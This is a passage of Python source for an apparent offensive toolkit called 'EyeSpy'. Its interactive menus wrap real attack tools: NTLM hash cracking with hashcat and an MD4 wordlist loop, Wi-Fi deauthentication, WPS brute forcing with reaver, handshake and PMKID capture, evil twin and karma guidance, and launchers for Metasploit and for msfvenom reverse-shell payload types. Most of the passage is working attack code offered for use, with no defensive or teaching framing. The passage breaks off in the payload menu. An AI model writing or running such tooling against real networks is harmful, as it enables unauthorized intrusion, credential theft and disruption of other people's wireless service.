        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               NTLM Cracker                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        hash_value = input(f"{Colors.YELLOW}[?] Enter NTLM hash: {Colors.END}").strip()
        
        if not hash_value or len(hash_value) != 32:
            print(f"{Colors.RED}[!] Invalid NTLM hash (should be 32 hex chars){Colors.END}")
            self.pause()
            return
        
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): {Colors.END}").strip()
        if not wordlist:
            wordlist = "/usr/share/wordlists/rockyou.txt"
        
        print(f"\n{Colors.BLUE}[*] Cracking NTLM hash...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Using hashcat for faster cracking{Colors.END}\n")
        
        if shutil.which("hashcat"):
            cmd = ["hashcat", "-m", "1000", "-a", "0", "--force", hash_value, wordlist]
            subprocess.run(cmd)
        else:
            print(f"{Colors.YELLOW}[!] hashcat not installed, using simple method...{Colors.END}")
            try:
                found = False
                with open(wordlist, 'r', errors='ignore') as f:
                    for i, line in enumerate(f):
                        if i % 10000 == 0:
                            print(f"{Colors.CYAN}[*] Tested {i} passwords...{Colors.END}")
                        
                        word = line.strip()
                        # NTLM is MD4 of UTF-16LE
                        import hashlib
                        md4_hash = hashlib.new('md4', word.encode('utf-16le')).hexdigest()
                        if md4_hash == hash_value:
                            print(f"{Colors.GREEN}[✓] Password found: {word}{Colors.END}")
                            found = True
                            break
                if not found:
                    print(f"{Colors.YELLOW}[!] Password not found{Colors.END}")
            except Exception as e:
                print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def brute_force_sim(self):
        """Brute force simulator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Brute Force Simulator             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        charset = input(f"{Colors.YELLOW}[?] Enter character set (default: abcdefghijklmnopqrstuvwxyz): {Colors.END}").strip()
        if not charset:
            charset = "abcdefghijklmnopqrstuvwxyz"
        
        min_len = input(f"{Colors.YELLOW}[?] Minimum length (default 1): {Colors.END}").strip()
        if not min_len:
            min_len = "1"
        
        max_len = input(f"{Colors.YELLOW}[?] Maximum length (default 4): {Colors.END}").strip()
        if not max_len:
            max_len = "4"
        
        print(f"\n{Colors.BLUE}[*] Calculating combinations...{Colors.END}")
        
        total = 0
        for length in range(int(min_len), int(max_len) + 1):
            combinations = len(charset) ** length
            total += combinations
            print(f"{Colors.GREEN}Length {length}: {combinations:,} combinations{Colors.END}")
        
        print(f"\n{Colors.GREEN}Total combinations: {total:,}{Colors.END}")
        
        speed = input(f"{Colors.YELLOW}[?] Enter guesses per second (default 1000): {Colors.END}").strip()
        if not speed:
            speed = "1000"
        
        seconds = total / int(speed)
        hours = seconds / 3600
        days = hours / 24
        years = days / 365
        
        print(f"\n{Colors.CYAN}Estimated time to crack:{Colors.END}")
        print(f"  {seconds:,.2f} seconds")
        print(f"  {hours:,.2f} hours")
        print(f"  {days:,.2f} days")
        print(f"  {years:,.2f} years")
        
        self.pause()
    
    def dictionary_attack(self):
        """Dictionary attack simulator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Dictionary Attack                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path: {Colors.END}").strip()
        
        if not wordlist or not os.path.exists(wordlist):
            print(f"{Colors.RED}[!] Wordlist not found{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Analyzing wordlist...{Colors.END}")
        
        total = 0
        lengths = {}
        with open(wordlist, 'r', errors='ignore') as f:
            for line in f:
                word = line.strip()
                total += 1
                l = len(word)
                lengths[l] = lengths.get(l, 0) + 1
        
        print(f"\n{Colors.GREEN}Wordlist statistics:{Colors.END}")
        print(f"  Total words: {total:,}")
        print(f"  Average length: {sum(l * c for l, c in lengths.items()) / total:.2f}")
        print(f"  Min length: {min(lengths.keys())}")
        print(f"  Max length: {max(lengths.keys())}")
        
        print(f"\n{Colors.CYAN}Length distribution:{Colors.END}")
        for length in sorted(lengths):
            percentage = (lengths[length] / total) * 100
            print(f"  {length}: {lengths[length]:,} ({percentage:.1f}%)")
        
        self.pause()
    
    def rule_attack(self):
        """Rule-based attack info"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Rule-based Attack                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Common password rules:{Colors.END}")
        print("""
  - Capitalization (password → Password)
  - Number substitution (e → 3, a → @, i → 1, o → 0)
  - Symbol substitution (s → $, a → @, i → !)
  - Year suffixes (password + year)
  - Leet speak (password → p@55w0rd)
  - Common patterns (123, !!, ., _)
  - Reversal (password → drowssap)
  - Duplication (password → passwordpassword)
  - Truncation (password → pass)
  - Extension (password → password123)
  
John the Ripper rules:
  /etc/john/john.conf
  /usr/share/john/rules/
  
Hashcat rules:
  /usr/share/hashcat/rules/
        """)
        
        self.pause()
    
    def combinator_attack(self):
        """Combinator attack info"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Combinator Attack                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Combinator Attack:{Colors.END}")
        print("""
Combines words from two wordlists to create new passwords.
  
Example: 
  Wordlist1: password, secret, admin
  Wordlist2: 123, 2024, !
  Result: password123, secret2024, admin!
  
Hashcat combinator attack:
  hashcat -a 1 hash.txt wordlist1.txt wordlist2.txt
  
John the Ripper combinator attack:
  john --wordlist=wordlist1.txt --wordlist=wordlist2.txt --stdout | john --stdin hash.txt
        """)
        
        self.pause()
    
    def wireless_attacks(self):
        """Wireless attacks menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│               WIRELESS ATTACKS               │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 15                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} WiFi Network Scanner
{Colors.GREEN}[02]{Colors.END} Airodump-ng
{Colors.GREEN}[03]{Colors.END} Aireplay-ng
{Colors.GREEN}[04]{Colors.END} Aircrack-ng
{Colors.GREEN}[05]{Colors.END} WPA Handshake Capture
{Colors.GREEN}[06]{Colors.END} WPS Attack (Reaver)
{Colors.GREEN}[07]{Colors.END} Deauthentication Attack
{Colors.GREEN}[08]{Colors.END} Evil Twin Attack
{Colors.GREEN}[09]{Colors.END} Karma Attack
{Colors.GREEN}[10]{Colors.END} WEP Cracking
{Colors.GREEN}[11]{Colors.END} WPA/WPA2 Cracking
{Colors.GREEN}[12]{Colors.END} PMKID Attack
{Colors.GREEN}[13]{Colors.END} WifiPhisher
{Colors.GREEN}[14]{Colors.END} BetterCAP
{Colors.GREEN}[15]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@wireless:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.wifi_scanner()
            elif choice == '2' or choice == '02':
                self.airodump()
            elif choice == '3' or choice == '03':
                self.aireplay()
            elif choice == '4' or choice == '04':
                self.aircrack()
            elif choice == '5' or choice == '05':
                self.handshake_capture()
            elif choice == '6' or choice == '06':
                self.wps_attack()
            elif choice == '7' or choice == '07':
                self.deauth_attack()
            elif choice == '8' or choice == '08':
                self.evil_twin()
            elif choice == '9' or choice == '09':
                self.karma_attack()
            elif choice == '10':
                self.wep_crack()
            elif choice == '11':
                self.wpa_crack()
            elif choice == '12':
                self.pmkid_attack()
            elif choice == '13':
                self.wifiphisher()
            elif choice == '14':
                self.bettercap_wireless()
            elif choice == '15':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def wifi_scanner(self):
        """WiFi network scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               WiFi Network Scanner           │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        interface = input(f"{Colors.YELLOW}[?] Enter wireless interface (e.g., wlan0): {Colors.END}").strip()
        
        if not interface:
            print(f"{Colors.RED}[!] No interface specified{Colors.END}")
            self.pause()
            return
        
        if not shutil.which("iwconfig") or not shutil.which("iwlist"):
            print(f"{Colors.RED}[!] Wireless tools not installed{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Scanning for networks on {interface}...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This may take a few seconds{Colors.END}\n")
        
        try:
            # Put interface in monitor mode
            subprocess.run(["sudo", "ifconfig", interface, "down"], capture_output=True)
            subprocess.run(["sudo", "iwconfig", interface, "mode", "monitor"], capture_output=True)
            subprocess.run(["sudo", "ifconfig", interface, "up"], capture_output=True)
            
            # Scan
            cmd = ["sudo", "iwlist", interface, "scan"]
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            # Parse and display networks
            networks = []
            current_net = {}
            
            for line in result.stdout.split('\n'):
                if "ESSID:" in line:
                    ssid = line.split('ESSID:"')[1].replace('"', '')
                    current_net['ssid'] = ssid
                elif "Address:" in line:
                    current_net['bssid'] = line.split('Address: ')[1]
                elif "Channel:" in line:
                    current_net['channel'] = line.split('Channel:')[1].strip()
                elif "Encryption key:" in line:
                    current_net['encryption'] = line.split('Encryption key:')[1]
                elif "Quality=" in line:
                    quality = line.split('Quality=')[1].split(' ')[0]
                    signal = line.split('Signal level=')[1].split(' ')[0] if 'Signal level=' in line else 'N/A'
                    current_net['quality'] = quality
                    current_net['signal'] = signal
                    networks.append(current_net)
                    current_net = {}
            
            # Display networks
            if networks:
                print(f"{Colors.GREEN}Found {len(networks)} networks:{Colors.END}\n")
                for i, net in enumerate(networks, 1):
                    print(f"{Colors.GREEN}{i}. SSID:{Colors.END} {net.get('ssid', 'Hidden')}")
                    print(f"   BSSID: {net.get('bssid', 'N/A')}")
                    print(f"   Channel: {net.get('channel', 'N/A')}")
                    print(f"   Quality: {net.get('quality', 'N/A')}")
                    print(f"   Signal: {net.get('signal', 'N/A')}")
                    print(f"   Encryption: {net.get('encryption', 'N/A')}\n")
            else:
                print(f"{Colors.YELLOW}[!] No networks found{Colors.END}")
            
            # Restore managed mode
            subprocess.run(["sudo", "ifconfig", interface, "down"], capture_output=True)
            subprocess.run(["sudo", "iwconfig", interface, "mode", "managed"], capture_output=True)
            subprocess.run(["sudo", "ifconfig", interface, "up"], capture_output=True)
            
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def airodump(self):
        """Airodump-ng interface"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Airodump-ng                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("airodump-ng"):
            print(f"{Colors.RED}[!] airodump-ng not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install aircrack-ng{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter wireless interface: {Colors.END}").strip()
        
        if not interface:
            print(f"{Colors.RED}[!] No interface specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}Airodump Options:{Colors.END}")
        print("  1. Scan all networks")
        print("  2. Scan specific channel")
        print("  3. Target specific BSSID")
        print("  4. Capture to file")
        
        opt = input(f"\n{Colors.YELLOW}[?] Choose option (1-4): {Colors.END}").strip()
        
        cmd = ["sudo", "airodump-ng", interface]
        
        if opt == '2':
            channel = input(f"{Colors.YELLOW}[?] Enter channel: {Colors.END}").strip()
            cmd = ["sudo", "airodump-ng", "-c", channel, interface]
        elif opt == '3':
            bssid = input(f"{Colors.YELLOW}[?] Enter BSSID: {Colors.END}").strip()
            channel = input(f"{Colors.YELLOW}[?] Enter channel: {Colors.END}").strip()
            cmd = ["sudo", "airodump-ng", "-c", channel, "--bssid", bssid, interface]
        elif opt == '4':
            filename = input(f"{Colors.YELLOW}[?] Enter output filename: {Colors.END}").strip()
            cmd = ["sudo", "airodump-ng", "-w", filename, interface]
        
        print(f"\n{Colors.BLUE}[*] Running airodump-ng...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Press Ctrl+C to stop{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Stopped{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def aireplay(self):
        """Aireplay-ng interface"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Aireplay-ng                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("aireplay-ng"):
            print(f"{Colors.RED}[!] aireplay-ng not installed{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter wireless interface: {Colors.END}").strip()
        bssid = input(f"{Colors.YELLOW}[?] Enter target BSSID: {Colors.END}").strip()
        
        if not interface or not bssid:
            print(f"{Colors.RED}[!] Interface and BSSID required{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}Attack types:{Colors.END}")
        print("  0. Deauthentication")
        print("  1. Fake authentication")
        print("  2. Interactive packet replay")
        print("  3. ARP request replay")
        print("  4. KoreK chopchop")
        print("  5. Fragmentation")
        print("  9. Injection test")
        
        attack = input(f"\n{Colors.YELLOW}[?] Choose attack type: {Colors.END}").strip()
        
        cmd = ["sudo", "aireplay-ng", "-" + attack, bssid, interface]
        
        print(f"\n{Colors.BLUE}[*] Running: {' '.join(cmd)}{Colors.END}")
        print(f"{Colors.YELLOW}[!] Press Ctrl+C to stop{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Stopped{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def aircrack(self):
        """Aircrack-ng interface"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Aircrack-ng                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("aircrack-ng"):
            print(f"{Colors.RED}[!] aircrack-ng not installed{Colors.END}")
            self.pause()
            return
        
        cap_file = input(f"{Colors.YELLOW}[?] Enter capture file (.cap): {Colors.END}").strip()
        
        if not os.path.exists(cap_file):
            print(f"{Colors.RED}[!] File not found{Colors.END}")
            self.pause()
            return
        
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): {Colors.END}").strip()
        if not wordlist:
            wordlist = "/usr/share/wordlists/rockyou.txt"
        
        cmd = ["aircrack-ng", "-w", wordlist, cap_file]
        
        print(f"\n{Colors.BLUE}[*] Running aircrack-ng...{Colors.END}")
        subprocess.run(cmd)
        
        self.pause()
    
    def handshake_capture(self):
        """WPA/WPA2 handshake capture"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           WPA/WPA2 Handshake Capture         │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        interface = input(f"{Colors.YELLOW}[?] Enter wireless interface: {Colors.END}").strip()
        bssid = input(f"{Colors.YELLOW}[?] Enter target BSSID: {Colors.END}").strip()
        channel = input(f"{Colors.YELLOW}[?] Enter channel: {Colors.END}").strip()
        
        if not all([interface, bssid, channel]):
            print(f"{Colors.RED}[!] All fields required{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Starting handshake capture...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This will run airodump-ng to capture the handshake{Colors.END}")
        print(f"{Colors.YELLOW}[!] In another terminal, run a deauth attack to force reconnection{Colors.END}\n")
        
        cmd = ["sudo", "airodump-ng", "-c", channel, "--bssid", bssid, "-w", "handshake", interface]
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Capture stopped{Colors.END}")
        
        self.pause()
    
    def wps_attack(self):
        """WPS attack using reaver"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               WPS Attack (Reaver)            │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("reaver"):
            print(f"{Colors.RED}[!] Reaver not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install reaver{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter wireless interface: {Colors.END}").strip()
        bssid = input(f"{Colors.YELLOW}[?] Enter target BSSID: {Colors.END}").strip()
        
        if not interface or not bssid:
            print(f"{Colors.RED}[!] Interface and BSSID required{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Starting WPS attack...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This can take hours. Press Ctrl+C to stop.{Colors.END}\n")
        
        cmd = ["sudo", "reaver", "-i", interface, "-b", bssid, "-vv"]
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Attack stopped{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def deauth_attack(self):
        """Deauthentication attack"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           Deauthentication Attack            │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        interface = input(f"{Colors.YELLOW}[?] Enter wireless interface: {Colors.END}").strip()
        bssid = input(f"{Colors.YELLOW}[?] Enter target BSSID: {Colors.END}").strip()
        
        if not interface or not bssid:
            print(f"{Colors.RED}[!] Interface and BSSID required{Colors.END}")
            self.pause()
            return
        
        client = input(f"{Colors.YELLOW}[?] Enter client MAC (optional, press Enter for broadcast): {Colors.END}").strip()
        
        if client:
            cmd = ["sudo", "aireplay-ng", "-0", "0", "-a", bssid, "-c", client, interface]
        else:
            cmd = ["sudo", "aireplay-ng", "-0", "0", "-a", bssid, interface]
        
        print(f"\n{Colors.BLUE}[*] Launching deauth attack...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Press Ctrl+C to stop{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Attack stopped{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def evil_twin(self):
        """Evil twin attack"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Evil Twin Attack               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] Evil twin requires multiple tools:{Colors.END}")
        print("  1. airbase-ng (create fake AP)")
        print("  2. dnsmasq (DHCP server)")
        print("  3. iptables (routing)")
        print("  4. hostapd (AP management)")
        print("\nSimplified steps:")
        print("  1. airbase-ng -e \"Target Network\" -c 6 wlan0")
        print("  2. Configure dnsmasq for DHCP")
        print("  3. Enable IP forwarding")
        print("  4. Set up iptables NAT")
        print("  5. Start web server for captive portal")
        
        self.pause()
    
    def karma_attack(self):
        """Karma attack"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Karma Attack                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] Karma attack responds to any probe request{Colors.END}")
        print("\nTools:")
        print("  - mana-toolkit")
        print("  - hostapd-mana")
        print("  - bettercap")
        print("\nBetterCAP example:")
        print("  sudo bettercap -eval \"set wifi.ap.ssid Karma; set wifi.handshakes.file karma.pcap; wifi.ap true\"")
        
        self.pause()
    
    def wep_crack(self):
        """WEP cracking"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               WEP Cracking                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] WEP cracking steps:{Colors.END}")
        print("  1. airodump-ng -c <channel> --bssid <bssid> -w wep wlan0")
        print("  2. aireplay-ng -1 0 -a <bssid> wlan0 (fake auth)")
        print("  3. aireplay-ng -3 -b <bssid> wlan0 (ARP replay)")
        print("  4. aircrack-ng wep-01.cap")
        
        self.pause()
    
    def wpa_crack(self):
        """WPA/WPA2 cracking"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               WPA/WPA2 Cracking              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] WPA/WPA2 cracking steps:{Colors.END}")
        print("  1. airodump-ng -c <channel> --bssid <bssid> -w handshake wlan0")
        print("  2. aireplay-ng -0 2 -a <bssid> wlan0 (deauth)")
        print("  3. aircrack-ng -w wordlist.txt handshake-01.cap")
        
        self.pause()
    
    def pmkid_attack(self):
        """PMKID attack"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               PMKID Attack                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] PMKID attack doesn't require clients or handshake{Colors.END}")
        print("\nUsing hcxdumptool:")
        print("  sudo hcxdumptool -i wlan0 -o capture.pcapng")
        print("\nConvert to hashcat format:")
        print("  hcxpcaptool -z pmkid.txt capture.pcapng")
        print("\nCrack with hashcat:")
        print("  hashcat -m 16800 pmkid.txt wordlist.txt")
        
        self.pause()
    
    def wifiphisher(self):
        """Wifiphisher"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Wifiphisher                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("wifiphisher"):
            print(f"{Colors.RED}[!] wifiphisher not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: git clone https://github.com/wifiphisher/wifiphisher.git{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Starting wifiphisher...{Colors.END}")
        subprocess.run(["sudo", "wifiphisher"])
        
        self.pause()
    
    def bettercap_wireless(self):
        """BetterCAP wireless"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               BetterCAP Wireless             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("bettercap"):
            print(f"{Colors.RED}[!] bettercap not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install bettercap{Colors.END}")
            self.pause()
            return
        
        interface = input(f"{Colors.YELLOW}[?] Enter wireless interface: {Colors.END}").strip()
        
        print(f"\n{Colors.CYAN}BetterCAP wireless modules:{Colors.END}")
        print("  wifi.ap          - Create fake AP")
        print("  wifi.deauth      - Deauth attack")
        print("  wifi.show        - Show networks")
        print("  wifi.assoc       - Association attack")
        print("  wifi.handshakes  - Capture handshakes")
        
        cmd = ["sudo", "bettercap", "-eval", f"set wifi.interface {interface}; wifi.recon on"]
        
        print(f"\n{Colors.BLUE}[*] Starting bettercap...{Colors.END}")
        subprocess.run(cmd)
        
        self.pause()
    
    def exploitation(self):
        """Exploitation tools menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│               EXPLOITATION TOOLS             │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 15                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} Metasploit Framework
{Colors.GREEN}[02]{Colors.END} Searchsploit
{Colors.GREEN}[03]{Colors.END} MSFvenom
{Colors.GREEN}[04]{Colors.END} Armitage
{Colors.GREEN}[05]{Colors.END} Cobalt Strike (info)
{Colors.GREEN}[06]{Colors.END} Empire Framework
{Colors.GREEN}[07]{Colors.END} PowerShell Empire
{Colors.GREEN}[08]{Colors.END} BeEF Framework
{Colors.GREEN}[09]{Colors.END} Social Engineering Toolkit
{Colors.GREEN}[10]{Colors.END} Commix
{Colors.GREEN}[11]{Colors.END} RouterSploit
{Colors.GREEN}[12]{Colors.END} Exploit-DB
{Colors.GREEN}[13]{Colors.END} VulnHub Search
{Colors.GREEN}[14]{Colors.END} Payload Generator
{Colors.GREEN}[15]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@exploit:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.metasploit()
            elif choice == '2' or choice == '02':
                self.searchsploit()
            elif choice == '3' or choice == '03':
                self.msfvenom()
            elif choice == '4' or choice == '04':
                self.armitage()
            elif choice == '5' or choice == '05':
                self.cobalt_strike()
            elif choice == '6' or choice == '06':
                self.empire()
            elif choice == '7' or choice == '07':
                self.ps_empire()
            elif choice == '8' or choice == '08':
                self.beef()
            elif choice == '9' or choice == '09':
                self.setoolkit()
            elif choice == '10':
                self.commix()
            elif choice == '11':
                self.routersploit()
            elif choice == '12':
                self.exploitdb()
            elif choice == '13':
                self.vulnhub()
            elif choice == '14':
                self.payload_gen()
            elif choice == '15':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def metasploit(self):
        """Launch Metasploit"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Metasploit Framework           │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("msfconsole"):
            print(f"{Colors.RED}[!] Metasploit not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install metasploit-framework{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Starting Metasploit...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Type 'exit' to return to EyeSpy{Colors.END}\n")
        
        subprocess.run(["msfconsole"])
        
        self.pause()
    
    def searchsploit(self):
        """Searchsploit exploit database"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Searchsploit                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("searchsploit"):
            print(f"{Colors.RED}[!] Searchsploit not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install exploitdb{Colors.END}")
            self.pause()
            return
        
        search = input(f"{Colors.YELLOW}[?] Enter search term: {Colors.END}").strip()
        
        if not search:
            print(f"{Colors.RED}[!] No search term{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Searching for '{search}'...{Colors.END}\n")
        
        cmd = ["searchsploit", search]
        subprocess.run(cmd)
        
        self.pause()
    
    def msfvenom(self):
        """MSFvenom payload generator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               MSFvenom Payload Generator     │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("msfvenom"):
            print(f"{Colors.RED}[!] Metasploit not installed{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.CYAN}Payload Types:{Colors.END}")
        print("  1. windows/meterpreter/reverse_tcp")
        print("  2. linux/x86/meterpreter/reverse_tcp")
        print("  3. android/meterpreter/reverse_tcp")
        print("  4. osx/x64/meterpreter/reverse_tcp")
        print("  5. python/meterpreter/reverse_tcp")
        print("  6. php/meterpreter/reverse_tcp")
        print("  7. java/meterpreter/reverse_tcp")
        print("  8. Custom")
        
